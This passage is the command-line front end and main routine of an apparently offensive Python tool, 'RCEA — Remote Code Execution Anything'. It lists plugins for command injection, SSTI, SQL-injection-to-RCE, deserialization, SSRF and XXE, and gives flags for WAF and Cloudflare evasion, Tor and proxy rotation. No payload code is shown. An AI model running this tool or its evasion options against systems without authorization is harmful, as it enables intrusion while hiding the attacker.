        raise argparse.ArgumentTypeError(f"invalid int value: {value}")
    if ivalue < 1:
        raise argparse.ArgumentTypeError("must be >= 1")
    return ivalue


def parse_args():
    parser = argparse.ArgumentParser(
        description=f"RCEA — Remote Code Execution Anything v{VERSION}",
        epilog="Authorized pentest / lab / CTF only.",
        add_help=False,
    )
    parser.add_argument("-h", "--help", action="store_true", dest="help", help="Show full help menu")
    parser.add_argument("-u", "--url", help="Target URL")
    parser.add_argument("-l", "--targets-file", help="File with target URLs (one per line)")
    parser.add_argument("-e", "--endpoint", help="Specific endpoint")
    parser.add_argument("--ewf", "--end-wordlist-file", dest="wordlist",
                        help="Endpoint wordlist file")
    parser.add_argument("-p", "--param", default="host", help="GET parameter")
    parser.add_argument("--interactive", "--int", action="store_true",
                        dest="interactive", help="Interactive mode")
    parser.add_argument("--plugins", help="Comma-separated plugin names "
                        "(cmdinj,eval,ssti,lfi,sqli,deser,ssrf,xxe,xss)")
    parser.add_argument("--proxy", help="HTTP/SOCKS proxy")
    parser.add_argument("--tor", action="store_true", help="Use Tor (socks5h://127.0.0.1:9050)")
    parser.add_argument("--delay", type=float, default=0.0, help="Delay between requests (s)")
    parser.add_argument("--rate-limit", type=float, default=0.0, help="Req/sec limit")
    parser.add_argument("--threads", type=positive_int, default=1, help="Parallel targets")
    parser.add_argument("--timeout", type=float, default=8.0)
    parser.add_argument("--evasion", choices=["stealth", "balanced", "aggressive"],
                        default="balanced")
    parser.add_argument("--oob-host", help="OOB callback host (e.g. x.interact.sh)")
    parser.add_argument("--user-agent", help="Custom User-Agent")
    parser.add_argument("--header", action="append", default=[],
                        help="Custom header (Key: Value), repeatable")
    parser.add_argument("--cookie", action="append", default=[],
                        help="Cookie (k=v), repeatable")
    parser.add_argument("--log", help="Log file")
    parser.add_argument("--output-json", help="JSON report path")
    parser.add_argument("--output-csv", help="CSV report path")
    parser.add_argument("--output-md", help="Markdown report path")
    parser.add_argument("--db", help="SQLite state DB path (resume support)")
    parser.add_argument("--resume", action="store_true", help="Resume from state DB")
    parser.add_argument("--max-output-bytes", type=int, default=200_000)
    parser.add_argument("--follow-redirects", action="store_true")
    parser.add_argument("--method", choices=["GET", "POST", "PUT", "PATCH", "DELETE"],
                        default=None,
                        help="HTTP method for plugin detect/exploit (default: GET)")
    parser.add_argument("--extra-field", action="append", default=[], help="Extra form field (k=v), repeatable (e.g. Submit=Submit)")
    parser.add_argument("--json-body", help="JSON body for POST/PUT/PATCH (overrides --extra-field)")
    parser.add_argument("--content-type", help="Override Content-Type header")
    parser.add_argument("--verbose", "-v", action="store_true", help="Print each HTTP request")
    parser.add_argument("--max-retries", type=positive_int, default=4, help="Retry attempts on WAF block (default: 4)")
    parser.add_argument("--max-backoff", type=float, default=60.0, help="Max backoff seconds (default: 60)")
    parser.add_argument("--proxy-file", help="File with proxy list (one per line)")
    parser.add_argument("--no-adaptive", action="store_true", help="Disable adaptive rate limiting")
    parser.add_argument("--plugin", help="Force run only this plugin (see --list-plugins)")
    parser.add_argument("--list-plugins", action="store_true", help="List available plugins and exit")
    parser.add_argument("--version", action="version", version=f"RCEA {VERSION}")
    return parser.parse_args()


def apply_config(args):
    CONFIG.proxy = args.proxy
    CONFIG.tor = args.tor
    CONFIG.delay = args.delay
    CONFIG.rate_limit_per_sec = args.rate_limit
    CONFIG.threads = args.threads
    CONFIG.timeout = args.timeout
    CONFIG.evasion = args.evasion
    CONFIG.oob_host = args.oob_host
    CONFIG.user_agent = args.user_agent
    CONFIG.log_file = args.log
    CONFIG.output_json = args.output_json
    CONFIG.output_csv = args.output_csv
    CONFIG.output_md = args.output_md
    CONFIG.db_path = args.db
    CONFIG.resume = args.resume
    CONFIG.max_output_bytes = args.max_output_bytes
    CONFIG.follow_redirects = args.follow_redirects
    CONFIG.verbose = args.verbose
    CONFIG.plugin = getattr(args, "plugin", None)
    CONFIG.method = (args.method or "GET").upper()
    CONFIG.method_explicit = args.method is not None
    CONFIG.wordlist = args.wordlist
    CONFIG.extra_fields = {}
    for ef in args.extra_field:
        if "=" in ef:
            k, v = ef.split("=", 1)
            CONFIG.extra_fields[k.strip()] = v.strip()
    CONFIG.json_body = args.json_body
    CONFIG.content_type = args.content_type
    CONFIG.max_retries = args.max_retries
    if CONFIG.max_retries < 1:
        console.print("[red][!] --max-retries must be >= 1[/red]")
        sys.exit(2)
    CONFIG.max_backoff = args.max_backoff
    CONFIG.adaptive_rate = not args.no_adaptive
    CONFIG.proxy_list = []
    CONFIG.proxy_file = None
    if args.proxy_file:
        if not os.path.isfile(args.proxy_file):
            console.print(f"[red][!] Proxy file not found: {args.proxy_file}[/red]")
            sys.exit(2)
        with open(args.proxy_file, encoding="utf-8") as fh:
            CONFIG.proxy_list = [l.strip() for l in fh if l.strip() and not l.strip().startswith("#")]
            CONFIG.proxy_file = args.proxy_file
    if args.wordlist and not os.path.isfile(args.wordlist):
        console.print(f"[red][!] Wordlist file not found: {args.wordlist}[/red]")
        sys.exit(2)

    CONFIG.custom_headers = {}
    CONFIG.cookies = {}
    for h in args.header:
        if ":" in h:
            k, v = h.split(":", 1)
            CONFIG.custom_headers[k.strip()] = v.strip()
    for c in args.cookie:
        if "=" in c:
            k, v = c.split("=", 1)
            CONFIG.cookies[k.strip()] = v.strip()


def banner():
    console.print(Panel.fit(
        f"[bold cyan]WST — Wolfmask Security Team[/bold cyan]\n"
        f"[bold red]RCEA v{VERSION} — Remote Code Execution Anything[/bold red]\n"
        f"[dim]Authorized pentest / lab / CTF only.[/dim]",
        border_style="cyan"
    ))

def print_help():
    from rich import box

    console.print(Panel.fit(
        f"[bold cyan]RCEA v{VERSION} — Remote Code Execution Anything[/bold cyan]\n"
        f"[dim]Wolfmask Security Team — Authorized pentest / lab / CTF only[/dim]",
        border_style="cyan"
    ))

    t = Table(title="Built-in Plugins", box=box.SIMPLE,
              show_header=True, header_style="bold magenta")
    t.add_column("Plugin", style="cyan", width=10)
    t.add_column("Vector", style="yellow", width=20)
    t.add_column("Description", style="white")
    for name, vec, desc in [
        ("cmdinj", "cmd_injection",    "GET/POST/JSON/header command injection"),
        ("eval",   "eval",             "Python/PHP/Node/Ruby/Java eval injection"),
        ("ssti",   "ssti",             "Jinja2/Twig/Freemarker/SpEL/Velocity"),
        ("lfi",    "lfi",              "Path traversal → log poisoning RCE"),
        ("sqli",   "sqli",             "MySQL/MSSQL/Postgres → RCE"),
        ("deser",  "deser",            "Python pickle / Java / PHP deserialization"),
        ("ssrf",   "ssrf",             "Internal probe, metadata, gopher/dict"),
        ("xxe",    "xxe",              "XML external entity file read / OOB"),
        ("xss",    "xss",              "Reflected XSS detection (raw reflection)"),
    ]:
        t.add_row(name, vec, desc)
    console.print(t)

    t2 = Table(title="Common Flags", box=box.SIMPLE,
               show_header=True, header_style="bold magenta")
    t2.add_column("Flag", style="cyan", width=32)
    t2.add_column("Description", style="white")

    def section(name):
        t2.add_row(f"[bold yellow]── {name} ──[/bold yellow]", "")

    section("Target")
    for flag, desc in [
        ("-u, --url <URL>",              "Target URL (single target)"),
        ("-l, --targets-file <FILE>",    "Multi-target from file (1 URL per line)"),
        ("--int, --interactive",         "Interactive mode (manual URL input)"),
    ]:
        t2.add_row(flag, desc)

    section("Scanning")
    for flag, desc in [
        ("--plugin <NAME>",              "Force a single plugin"),
        ("--plugins <LIST>",             "Comma-separated plugin list"),
        ("-e, --endpoint <PATH>",        "Specific endpoint (e.g. /ping)"),
        ("-p, --param <NAME>",           "Parameter to inject (default: host)"),
        ("--ewf, --end-wordlist-file",   "Endpoint wordlist file"),
        ("--threads <N>",                "Parallel targets (default: 1)"),
        ("--timeout <SEC>",              "HTTP timeout (default: 8)"),
    ]:
        t2.add_row(flag, desc)

    section("Request")
    for flag, desc in [
        ("--method <METHOD>",            "GET | POST | PUT | PATCH | DELETE (default: GET)"),
        ("--extra-field <k=v>",          "Extra form field, repeatable (e.g. Submit=Submit)"),
        ("--json-body <JSON>",           "JSON body for POST/PUT/PATCH (overrides form)"),
        ("--content-type <CT>",          "Override Content-Type header"),
    ]:
        t2.add_row(flag, desc)

    section("Network / WAF")
    for flag, desc in [
        ("--proxy <URL>",                "HTTP/SOCKS proxy"),
        ("--tor",                        "Use Tor (socks5h://127.0.0.1:9050)"),
        ("--proxy-file <FILE>",          "File with proxy list (1 per line)"),
        ("--delay <SEC>",                "Delay between requests"),
        ("--rate-limit <N>",             "Requests per second limit"),
        ("--no-adaptive",                "Disable adaptive rate limiting"),
        ("--max-retries <N>",            "Retry attempts on WAF block (default: 4)"),
        ("--max-backoff <SEC>",          "Max backoff seconds (default: 60)"),
        ("--evasion <PROFILE>",          "stealth | balanced | aggressive"),
        ("--oob-host <HOST>",            "OOB callback host (interact.sh / self-hosted)"),
        ("--user-agent <UA>",            "Custom User-Agent"),
        ("--header <K: V>",              "Custom header (repeatable)"),
        ("--cookie <k=v>",               "Cookie (repeatable)"),
        ("--follow-redirects",           "Follow redirects"),
    ]:
        t2.add_row(flag, desc)

    section("Output / State")
    for flag, desc in [
        ("--log <FILE>",                 "Log file"),
        ("--output-json <FILE>",         "JSON report"),
        ("--output-csv <FILE>",          "CSV report"),
        ("--output-md <FILE>",           "Markdown report"),
        ("--db <FILE>",                  "SQLite state DB (resume support)"),
        ("--resume",                     "Resume from state DB"),
        ("--max-output-bytes <N>",       "Shell output limit (default: 200000)"),
    ]:
        t2.add_row(flag, desc)

    section("Misc")
    for flag, desc in [
        ("--list-plugins",               "List available plugins and exit"),
        ("-v, --verbose",                "Print every HTTP request"),
        ("--version",                    "Show version"),
        ("-h, --help",                   "Show this help"),
    ]:
        t2.add_row(flag, desc)

    console.print(t2)

    console.print(Panel(
        "[bold green]Quick Examples[/bold green]\n"
        "[cyan]# scan a single target with all plugins[/cyan]\n"
        "python rcea.py -u http://127.0.0.1:5000\n\n"
        "[cyan]# force only the eval plugin[/cyan]\n"
        "python rcea.py -u http://127.0.0.1:5000 --plugin eval -v\n\n"
        "[cyan]# interactive mode[/cyan]\n"
        "python rcea.py --int\n\n"
        "[cyan]# multi-target from file + JSON report[/cyan]\n"
        "python rcea.py -l targets.txt --output-json out.json\n\n"
        "[cyan]# SSRF + OOB callback[/cyan]\n"
        "python rcea.py -u http://target --plugin ssrf --oob-host abc.interact.sh\n\n"
        "[cyan]# XXE file read[/cyan]\n"
        "python rcea.py -u http://target --plugin xxe\n\n"
        "[cyan]# Reflected XSS[/cyan]\n"
        "python rcea.py -u http://target --plugin xss -v\n\n"
        "[cyan]# DVWA command injection (POST form)[/cyan]\n"
        "python rcea.py -u http://dvwa.local/vulnerabilities/exec/ \\\n"
        "  --plugin cmdinj --method POST --param ip \\\n"
        "  --extra-field Submit=Submit -v\n\n"
        "[cyan]# API JSON command injection[/cyan]\n"
        "python rcea.py -u http://api.local/api/exec \\\n"
        "  --plugin cmdinj --method POST --param cmd \\\n"
        "  --json-body '{\"host\":\"x\",\"cmd\":\"y\"}' -v\n\n"
        "[cyan]# bypass WAF / Cloudflare[/cyan]\n"
        "python rcea.py -u https://target.com --evasion stealth --max-retries 6\n\n"
        "[cyan]# manual cf_clearance + proxy rotation[/cyan]\n"
        "python rcea.py -u https://target.com \\\n"
        "  --cookie cf_clearance=xxx --user-agent 'Mozilla/5.0 ...' \\\n"
        "  --proxy-file proxies.txt --evasion stealth",
        border_style="green",
        expand=False,
    ))

    console.print(Panel.fit(
        "[bold red]⚠ Authorized pentest only[/bold red]\n"
        "[dim]Use without written permission is illegal. The author is not responsible for misuse.[/dim]",
        border_style="red"
    ))

def list_plugins():
    """Short plugin list — for --list-plugins."""
    t = Table(title="Available Plugins", show_header=True, header_style="bold magenta")
    t.add_column("Name", style="cyan", width=10)
    t.add_column("Vector", style="yellow", width=20)
    for P in PLUGINS:
        t.add_row(P.name, P.vector)
    console.print(t)

def install_signal_handler():
    def handler(signum, frame):
        console.print("\n[yellow][!] SIGINT — saving state and exiting...[/yellow]")
        STOP_EVENT.set()
        if STATE_DB:
            STATE_DB.close()
        LOG.close()
        sys.exit(130)
    signal.signal(signal.SIGINT, handler)


# ============================================================================
# MAIN
# ============================================================================

def main():
    global LOG, STATE_DB

    args = parse_args()

    if args.help:
        print_help()
        sys.exit(0)
    
    apply_config(args)

    if CONFIG.resume and not CONFIG.db_path:
        console.print("[red][!] --resume requires --db <file>.[/red]")
        sys.exit(2)

    LOG = Logger(CONFIG.log_file)

    if CONFIG.db_path:
        STATE_DB = StateDB(CONFIG.db_path)

    install_signal_handler()
    banner()

    if getattr(args, "list_plugins", False):
        list_plugins()
        sys.exit(0)

    plugin_names = (
        [p.strip() for p in args.plugins.split(",") if p.strip()]
        if args.plugins else None
    )

    if args.interactive:
        interactive_mode(plugin_names)
    elif args.url:
        run_target_flow(args.url, endpoint=args.endpoint,
                        param=args.param, wordlist=args.wordlist,
                        plugin=getattr(args, "plugin", None),
                        plugins=plugin_names)
    elif args.targets_file:
        try:
            targets = load_targets(args.targets_file)
        except OSError as e:
            console.print(f"[red][!] Failed to read targets file: {e}[/red]")
            sys.exit(2)
        scan_multi(targets, plugin_names)
    elif CONFIG.resume and STATE_DB:
        console.print("[yellow][!] Resume mode — processing queue...[/yellow]")
        for f in STATE_DB.load_findings():
            REPORTER.add(f)
        while True:
            q = STATE_DB.pop_queue()
            if not q:
                break
            q_plugins = [p.strip() for p in (q["vector"] or "").split(",") if p.strip()] or None
            q_param = q["param"] or "host"
            if q["endpoint"]:
                scan_single_endpoint(q["endpoint"], q_param, q_plugins, _queue_id=q["id"])
            else:
                scan_target(q["target"], q_plugins, param=q_param, _queue_id=q["id"])
            STATE_DB.mark_done(q["id"])
    elif CONFIG.resume:
        console.print("[red][!] --resume requires --db <file>.[/red]")
        sys.exit(2)
    else:
        console.print("[red][!] No target given. Use -u, -l, --interactive, or --resume.[/red]")
        sys.exit(2)

    # reports
    if CONFIG.output_json:
        REPORTER.to_json(CONFIG.output_json)
        console.print(f"[green][+] JSON report: {CONFIG.output_json}[/green]")
    if CONFIG.output_csv:
        REPORTER.to_csv(CONFIG.output_csv)
        console.print(f"[green][+] CSV report: {CONFIG.output_csv}[/green]")
    if CONFIG.output_md:
        REPORTER.to_md(CONFIG.output_md)
        console.print(f"[green][+] MD report: {CONFIG.output_md}[/green]")

    REPORTER.print_table()

    if STATE_DB:
        STATE_DB.close()
    LOG.close()

    if REPORTER.findings:
        sys.exit(0)   # vuln found
    sys.exit(3)       # no vuln


if __name__ == "__main__":
    main()